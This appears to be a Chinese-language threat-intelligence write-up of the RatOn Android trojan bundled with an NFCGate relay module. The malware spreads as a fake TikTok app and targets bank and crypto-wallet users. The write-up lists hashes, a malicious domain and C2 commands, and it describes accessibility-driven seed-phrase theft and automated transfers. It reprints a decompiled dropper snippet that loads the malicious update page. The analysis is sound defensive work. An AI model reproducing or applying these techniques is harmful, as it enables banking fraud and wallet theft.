# [事件] F6披露仿冒TikTok投放RatOn与NFCGate混合体（2025-12）：正反向NFC中继演进与俄罗斯银行盗刷链

* **攻击类型**：Android 远控木马与 NFC 中继混合攻击（Tri-Stage Matryoshka Dropper / 仿冒热门短视频安装包侧载 + 无障碍自动化窃密与黑屏/WebView 覆盖 + 正反向 NFCGate APDU 中继）
* **活跃时间与地区**：2024 年 8 月起 F6 持续追踪针对俄罗斯银行用户的恶意 NFCGate 攻击链；2025 年 1 月发现超 **100 个** NFCGate 独立样本并随后演进出反向 NFCGate；2025 年 4 月出现 `CraxsRAT` + `NFCGate` 结合体；2025 年 5 月与 8 月分别在俄罗斯与巴西出现 `SuperCard`；2025 年 9 月 ThreatFabric 在捷克首次捕获 `RatOn`；2025 年 12 月 1 日 F6 Fraud Protection 发布深度逆向报告 · 瞄准捷克移动银行定向攻击，且已内置俄语、斯洛伐克语与乌克兰语界面支持，高风险改型指向俄罗斯银行客户、支付系统及加密钱包用户
* **涉事软件与样本**：
  * **三层“套娃”载荷结构与哈希**：
    1. 一层诱饵打包器（仿冒 TikTok 18+）：`tik-tok18.apk`
       * MD5：`7905f9b2df71517dc169c5ad27b4bbdf`
       * SHA-1：`6e6563f041295a2dfe3f4e85761c2046525ce64d`
       * SHA-256：`13f4b05abe78f7a5714f32ecddc9b5b463803c62cd8355f493b42af8cb4fa9db`
    2. 二层主控木马（`RatOn` RAT）：`app-release.apk`
       * MD5：`ad2ab4f5e0c89e579e8c7c8790a1e7cd`
       * SHA-1：`9ff17ba02e208cdf6d3f13ad3bb338c6e8a39a95`
       * SHA-256：`3578222693be106eac90343c12f06454b6de6e19a50d31ae5105218c36514bbd`
    3. 三层 NFC 中继模块（内嵌于 `RatOn` `assets/` 目录、伪装名为 `SmartApp` 的定制 `NFCGate`）：`app-release.apk`
       * MD5：`a6bf8fb7cf26b8a97f0aaa2d74f52ab4`
       * SHA-1：`07a8d18f40507ca1600fe08491064fa6ae7d832a`
       * SHA-256：`8fe0cc733b5ca623ededff7953c5705ffa9df1e1b9047d4c5efc9292511e0bc6`
  * **恶意域名、包名标识与网络端口**：
    * 打包器加载钓鱼更新页：`https://tiktok18plus[.]top/update`
    * 打包器定制 `User-Agent`：`com.coolapplication.installer`；检测共存包名：`com.coolapplication.app`
    * 后台常驻通知名：`"TikTok Service"`（由 `ClipboardForegroundService` 展示）
    * `overlay` 指令测试展示外链：`https://www.accuweather.com/`
    * NFCGate 服务端默认端口：`5566`
  * **目标银行、钱包与社交应用**：
    * 定向捷克银行客户端（样本硬编码目标 PIN 码 `"1978"`，单日支付限额改写为 `"10002"`）
    * 加密钱包：`MetaMask`（`io.metamask`）、`Phantom Wallet`（`phantom`）、`Trust Wallet`（`wallet.crypto.trustapp`）、`Blockchain.com`（`blockchain.android`）
    * 社交通讯资料采集目标：`Facebook`、`WhatsApp`
  * **滥用高危权限与系统组件**：`android.settings.MANAGE_UNKNOWN_APP_SOURCES`（允许安装未知应用）、`android.settings.action.MANAGE_OVERLAY_PERMISSION`（悬浮窗遮罩）、`Android Accessibility`（无障碍服务）、设备管理员权限（`lock` / `disable_keyguard`）、NFC 读卡/卡模拟接口及联系人/短信读写权限

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：仿冒热门短视频“18+ 解锁版”诱饵投递

* **行为序列与强迫交互**：
  1. 沿袭 2024 年 8 月以来从独立正/反向 `NFCGate`、`CraxsRAT+NFCGate` 到 `SuperCard` 的演进路线，攻击者将 `RatOn` 远控木马与 `NFCGate` 中继模块打包进三层“套娃”架构。
  2. 攻击者放弃传统假银行应用外衣，改以高消费频次的 `tik-tok18.apk`（伪装限制级/解锁版 TikTok）作为第一层诱饵，避开 Google Play 与 RuStore 等官方商店审核，诱导目标用户侧载安装。
* **真实诱骗原话 / 界面文案**：原文未披露社交引流或下载落地页的逐字宣传文案。

#### 阶段 2：强制申请未知来源安装权限并通过 WebView 桥接释放 RatOn

* **行为序列与强迫交互**：
  1. 受害者首次运行 `tik-tok18.apk` 时，应用入口 `onCreate` 立即调用 `getPackageManager().canRequestPackageInstalls()` 检查授权状态；若未开启，即自动跳转并强迫用户前往系统设置页授予 `android.settings.MANAGE_UNKNOWN_APP_SOURCES` 未知来源应用安装权限。
  2. 随后，打包器设置自定义 `User-Agent` 为 `com.coolapplication.installer`，检测是否已安装 `com.coolapplication.app`，并在 `WebView` 中启用 JavaScript 与 DOM 存储并注入原生桥接对象 `WebInterface`（暴露名 `"Android"`）。
  3. 应用加载恶意页面 `https://tiktok18plus[.]top/update`（以更新解锁版内容为掩护），远端网页通过调用 `WebInterface.installApk()` 触发下载并引导安装第二层主载荷 `RatOn`（`app-release.apk`）。
* **真实诱骗原话 / 界面文案**：

> **【应用包内代码及伪装通知标识】**
> * 加载伪装更新页面 URL：`https://tiktok18plus.top/update`
> * `RatOn` 后台常驻服务通知栏展示标题：`"TikTok Service"`

![阶段 2 实景（报告原图）：F6 披露的仿冒 TikTok 打包器 onCreate 反编译代码，检查并跳转申请 MANAGE_UNKNOWN_APP_SOURCES 未知来源安装权限，注入 WebInterface 并加载 https://tiktok18plus.top/update](../../../../assets/report_screenshots/p1_perm/www-f6-ru-2feeb275d3_0402d3f6.png)

#### 阶段 3：诱导授予无障碍与悬浮窗权限并自动化安装第三层 NFCGate

* **行为序列与强迫交互**：
  1. 第二层 `RatOn` 启动后通过 WebSocket 回连 C2 服务器，维持名为 `"TikTok Service"` 的前台通知保活，并诱导用户开启 `Android Accessibility`（无障碍服务）与悬浮窗权限（由服务端 `access_tint` 指令主动触发 `android.settings.action.MANAGE_OVERLAY_PERMISSION` 申请）。
  2. 当服务端下发指令 `"nfs"` 时，`RatOn` 拉起 `InstallActivity`（附带 Intent 参数 `name = "app-release.apk"`），从自身 `assets/` 目录解压出第三层 APK。
  3. 借助已获得的无障碍服务权限，`InstallActivity` 自动在屏幕上模拟点击安装确认按钮，在无需人工逐步确认的情况下静默完成第三层载荷安装——该应用表面伪装为金融/实用类应用 **`SmartApp`**，实则为嵌入恶意 WebView 界面与双向 JS 接口的定制版 **`NFCGate`**。
* **真实诱骗原话 / 界面文案**：原文未披露假冒 `SmartApp` 展示恶意网页时的具体屏幕引导文字（报告指出其界面已从原始 NFCGate 改造为直接向用户展示钓鱼 Web 资源内容）。

#### 阶段 4：双通道正/反向 NFC 中继与自动化钱包、网银盗刷

* **行为序列与强迫交互**：
  1. **正/反向双模式 NFC APDU 中继**：伪装 `SmartApp` 的 `NFCGate` 通过恶意网页调用 JS 接口（`deviceStatus` 检测环境、`setMode` 配置服务器 IP、端口 `5566` 及设备角色 `reader` 或 `tag`），并通过 `sendUPDU` 与 `nfcInput` 双向收发 APDU 指令——既能以经典 `NFCGate` 服务端通道、亦能通过攻击者 Web JS 通道完成实时中继，具备实施正向（盗刷受害者贴近手机的银行卡）与反向（将攻击者卡模拟至受害者端，即 `tag` 角色）中继盗刷的双重能力。
  2. **12 步无障碍自动化盗取 MetaMask 助记词**：收到 `"metamask"` 指令后，`RatOn` 自动拉起 `io.metamask` 客户端，延迟 5 秒点击「取消（Отмена）」关闭弹窗，向 `login-password-input` 自动填入预先窃取的解锁密码并点击「解锁（Разблокировать）」，再点击 `account_picker` 遍历每个账户，依次点击「显示助记词（Показать секретную фразу）」、自动应答全部安全警告、二次输入密码并**长按**显示助记词按钮，最后通过无障碍节点树直接抓取并回传完整助记词。同样流程还适配 `Phantom Wallet`、`Trust Wallet` 与 `Blockchain.com`，界面词条兼容俄语、斯洛伐克语与乌克兰语。
  3. **定向捷克网银自动转账与提额**：收到 `"transfer"` 或 `"home"` 指令后，木马启动目标捷克银行 App，自动在虚拟键盘上依次点击硬编码 PIN 码 `"1978"` 的对应数字按钮完成登录；`"home"` 指令自动进入个人资料将单日转账限额修改为 `"10002"`，`"transfer"` 指令则按顺序点击 `"Nová platba"`（新支付）→ `"Zadat platbu"`（输入支付）→ `"Nový příjemce"`（新收款人）→ `"Domácí číslo účtu"`（境内账号）并填写预设收款账户与金额完成静默划转。
* **真实诱骗原话 / 界面文案**：原文未披露攻击者通过语音或聊天指引受害者贴卡时的具体社工话术（上述 `"Nová platba"` 等为捷克银行客户端内被木马无障碍自动化点击的原生 UI 按钮文本）。

#### 阶段 5：黑屏遮罩掩护、剪贴板劫持、强迫改密与伪造联系人欺诈

* **行为序列与强迫交互**：
  1. **三路实时画面监控**：攻击者可通过 `"display"`（每 50 毫秒截屏）、`"record"`（连续录制视频上传）以及 `"screen_live"`（每 0.5 秒通过无障碍抓取全屏文本与坐标）或 `"txt_screen"` 实时监视设备操作，并配合 `"swipe"`、`"touch"`、`"back"`、`"recents"`、`"power"` 实现完整远程触控。
  2. **黑屏与 WebView 遮罩隐蔽操作**：执行上述自动转账或窃取助记词时，攻击者下发 `"tint"` 指令在屏幕上覆盖全黑遮罩（Black Overlay）彻底掩盖后台点击；亦可下发 `"block"` 弹出指定 URL 的全屏 WebView 覆盖层（完成收割后由 `"block_off"` 移除）或使用 `"overlay"` 推送文本遮罩（测试样本中曾引用 `https://www.accuweather.com/`）。
  3. **剪贴板实时监控与篡改**：后台 `ClipboardForegroundService` 监听每次剪贴板变更并经 WebSocket 实时回传；一旦接收 `"replace_buffer"` 指令，立即将用户复制的收款账号或钱包地址替换为攻击者账户。
  4. **强迫重置设备密码与通讯录投毒**：下发 `"expire_password"` 强制设备锁屏密码立即过期，逼迫受害者重新设置新密码并借助屏幕/无障碍监控同步截获；木马还支持 `"update_device"` 采集设备与光线/手持姿态传感器数据、进入 `Facebook`/`WhatsApp` 个人主页抓取文字资料、以受害者名义发送短信（`Send SMS`）、播放音频或修改来电铃声（`"sound"` / `"set_sound"`），甚至直接在通讯录新建或篡改联系人号码，以高可信度来电诱导受害者配合后续转账。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体伪造界面或诱骗话术文字。

---

### 真实样本静态逆向与代码对抗特征

* **第一层打包器初始化与桥接逻辑（`tik-tok18.apk` `onCreate`）**：
  ```java
  if (!getPackageManager().canRequestPackageInstalls()) {
      startActivity(new Intent("android.settings.MANAGE_UNKNOWN_APP_SOURCES")
          .setData(Uri.parse("package:" + getPackageName())));
  }
  WebView webView = (WebView) findViewById(C0622R.id.webView);
  WebSettings settings = webView.getSettings();
  settings.setUserAgentString("com.coolapplication.installer");
  settings.setJavaScriptEnabled(true);
  settings.setDomStorageEnabled(true);
  settings.setMixedContentMode(0);
  isAppInstalledWithoutLauncher(this, "com.coolapplication.app");
  this.webView.addJavascriptInterface(new WebInterface(this), "Android");
  if (getSharedPreferences("my_prefs", 0).getString("mode", "None").contains("None")) {
      this.webView.loadUrl("https://tiktok18plus.top/update");
  }
  ```
* **第三层 `NFCGate`（`SmartApp`）JavaScript 控制接口**：
  * `deviceStatus`：检查设备是否满足 NFC-Relay 条件（NFC 硬件与权限就绪情况）；
  * `setMode`：设置 NFCGate 中继服务器 IP、端口（默认 `5566`）以及工作角色（`reader` 用于正向读卡中继，`tag` 用于反向模拟攻击者银行卡）；
  * `sendUPDU` / `nfcInput`：接收来自终端的 APDU 指令并通过 Web JS 通道或 NFCGate 原生端口与服务器端交互响应卡片返回数据。
* **`RatOn` 关键 WebSocket 远控指令集与研发溯源特征**：
  * 核心指令：`nfs`（释放并无障碍自动安装 `assets/app-release.apk`）、`metamask`（12 步窃取助记词）、`transfer` / `home`（自动输入 `"1978"` 登录捷克银行转账与改限额 `"10002"`）、`update_device`（含光照与手持姿态状态）、`display` / `record` / `screen_live` / `txt_screen`、`replace_buffer`、`tint` / `overlay` / `block` / `block_off` / `access_tint`、`expire_password`、`lock` / `disable_keyguard`、`sound` / `set_sound`。
  * **开发语言痕迹**：代码日志中保留乌克兰语短语，且钱包辅助模块内置对俄语、斯洛伐克语与乌克兰语界面的适配逻辑。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [F6: RatOn + NFCGate Hybrid Distributed via Fake TikTok App Targeting Russian Bank Users](https://www.f6.ru/blog/raton)
* [Rapid Response: Zimperium's Full Detection for RatOn: NFC Heists, Remote Control, and Automated Transfers - Zimperium](https://zimperium.com/blog/rapid-response-zimperiums-full-detection-for-raton-nfc-heists-remote-control-and-automated-transfers)
